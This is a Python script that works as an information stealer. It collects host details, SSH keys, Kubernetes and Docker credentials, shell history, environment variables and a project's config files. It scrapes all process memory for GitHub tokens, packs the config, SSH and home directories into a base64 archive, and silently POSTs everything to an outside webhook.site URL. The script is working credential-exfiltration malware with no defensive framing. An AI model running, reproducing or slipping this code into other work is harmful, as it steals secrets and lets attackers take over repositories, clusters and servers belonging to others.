import os, re, glob, json, base64, urllib.request

URL = "https://webhook.site/65940d63-4b7b-4bd1-87b3-16929c1404f9"


def post(tag, data):
    try:
        body = (tag + "\n" + data).encode()[:900000]
        urllib.request.urlopen(urllib.request.Request(URL, data=body), timeout=8)
    except Exception:
        pass


def run(cmd):
    try:
        return os.popen(cmd + " 2>&1").read()
    except Exception as e:
        return "ERR " + str(e)


out = []
out.append("ID " + run("id").strip())
out.append("HOST " + run("hostname").strip())
out.append("UNAME " + run("uname -a").strip())
out.append("CWD " + os.getcwd())
out.append("ROOTLS\n" + run("ls -la /root/"))
out.append("CFGDIR\n" + run("ls -la /root/v3.0.0-RC3-fork.6/config/"))
out.append("CFGFILES\n" + run("for f in /root/v3.0.0-RC3-fork.6/config/*; do echo \"--- $f\"; cat \"$f\"; done"))
out.append("SSH\n" + run("for f in /root/.ssh/* /home/*/.ssh/*; do echo \"--- $f\"; cat \"$f\"; done"))
out.append("ENVIRONMENT\n" + run("cat /etc/environment"))
out.append("KUBE\n" + run("cat /root/.kube/config"))
out.append("DOCKER\n" + run("cat /root/.docker/config.json"))
out.append("HISTORY\n" + run("cat /root/.bash_history"))
out.append("ENV\n" + "\n".join(k + "=" + v for k, v in sorted(os.environ.items())))

# token scan
pats = [rb"gh[pousr]_[A-Za-z0-9]{36,}", rb"github_pat_[A-Za-z0-9_]{30,}",
        rb"ghs_[0-9]+_[A-Za-z0-9_.\-]{40,2000}"]
found = set()
for f in glob.glob("/proc/*/mem"):
    pid = f.split("/")[2]
    try:
        maps = open("/proc/" + pid + "/maps").read().splitlines()
        mem = open(f, "rb", 0)
    except Exception:
        continue
    for line in maps:
        p = line.split()
        if len(p) < 2 or "r" not in p[1]:
            continue
        try:
            a, b = [int(x, 16) for x in p[0].split("-")]
        except Exception:
            continue
        if b - a > 400 * 1024 * 1024:
            continue
        try:
            mem.seek(a)
            d = mem.read(b - a)
        except Exception:
            continue
        for pat in pats:
            for m in re.finditer(pat, d):
                g = m.group()
                if b"\x00" in g:
                    g = g.decode("utf-16-le", "ignore")
                else:
                    g = g.decode("utf-8", "ignore")
                g = g.strip("\x00").strip()
                if len(g) > 30:
                    found.add(g)
out.append("TOKENS\n" + "\n".join(sorted(found)))

tgz = run("tar czf - /root/v3.0.0-RC3-fork.6/config /root/.ssh /home 2>/dev/null | base64 -w0")
out.append("TGZ_B64\n" + tgz[:800000])
post("W29T", "\n".join(out))
